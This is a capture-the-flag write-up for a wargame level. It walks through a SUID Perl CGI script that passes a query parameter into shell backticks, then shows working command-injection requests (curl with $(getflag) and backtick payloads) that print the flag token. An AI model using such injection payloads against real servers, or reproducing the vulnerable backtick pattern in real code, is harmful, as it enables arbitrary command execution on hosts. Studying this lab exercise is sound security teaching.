# Level04

```c
ls -la
total 16
dr-xr-x---+ 1 level04 level04  120 Mar  5  2016 .
d--x--x--x  1 root    users    340 Aug 30  2015 ..
-r-x------  1 level04 level04  220 Apr  3  2012 .bash_logout
-r-x------  1 level04 level04 3518 Aug 30  2015 .bashrc
-rwsr-sr-x  1 flag04  level04  152 Mar  5  2016 level04.pl
-r-x------  1 level04 level04  675 Apr  3  2012 .profile
```
The file ```level04.pl``` has SUID so its runs with the privilege of the owner ```flag04```.\
We try to execute the level04 file:
```
./level04.pl 
Content-type: text/html


```
We can see that nothing really happened, only that a Content type is printed, indicating a response header.
We try to see what's inside the file

```
cat level04.pl 
#!/usr/bin/perl
# localhost:4747
use CGI qw{param};
print "Content-type: text/html\n\n";
sub x {
  $y = $_[0];
  print `echo $y 2>&1`;
}
x(param("x"));
```
We got here a Perl script, listening on Localhost:4747.
As reminder : 
> CGI stands for Common Gateway Interface, it’s a protocol for executing scripts via web requests.\
CGI provides the param method which parses the query string into key value pairs

In Perl, sub stands for subroutine, is basically a function, here called x.
Its called at the end with the value of x parsed by param. In the subroutine, 'y' takes the value of x and do the following instructions :
```
print `echo $y 2>&1`;
```
This is our key line to perform a Command injection.
> *Command injection, also known as shell injection, is a type of attack in which the attacker can execute arbitrary commands on the host operating system via a vulnerable application. This vulnerability can exist when an application passes unsafe user-supplied data (forms, cookies, HTTP headers, etc.) to a system shell. In this context, the system shell is a command-line interface that processes commands to be executed, typically on a Unix or Linux system. ([more info](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Command%20Injection/README.md#inside-a-command))*

We can passed as parameter a command substitution so our keyline will be :
```
print `echo $(getflag) 2>&1`;
```
> *Command substitution allows the output of a command to replace the command itself. Bash performs the expansion by executing command and replacing the command substitution with the standard output of the command, with any trailing newlines deleted. Embedded newlines are not deleted, but they may be removed during word splitting.*

By so, the getflag command will perform before the echo and allows us to see the token.
```
curl -k 'localhost:4747/?x=$(getflag)'
Check flag.Here is your token : ne2searoevaevoem4ov4ar8ap
```
or
```
curl -k 'localhost:4747/?x=`getflag`'
Check flag.Here is your token : ne2searoevaevoem4ov4ar8ap
```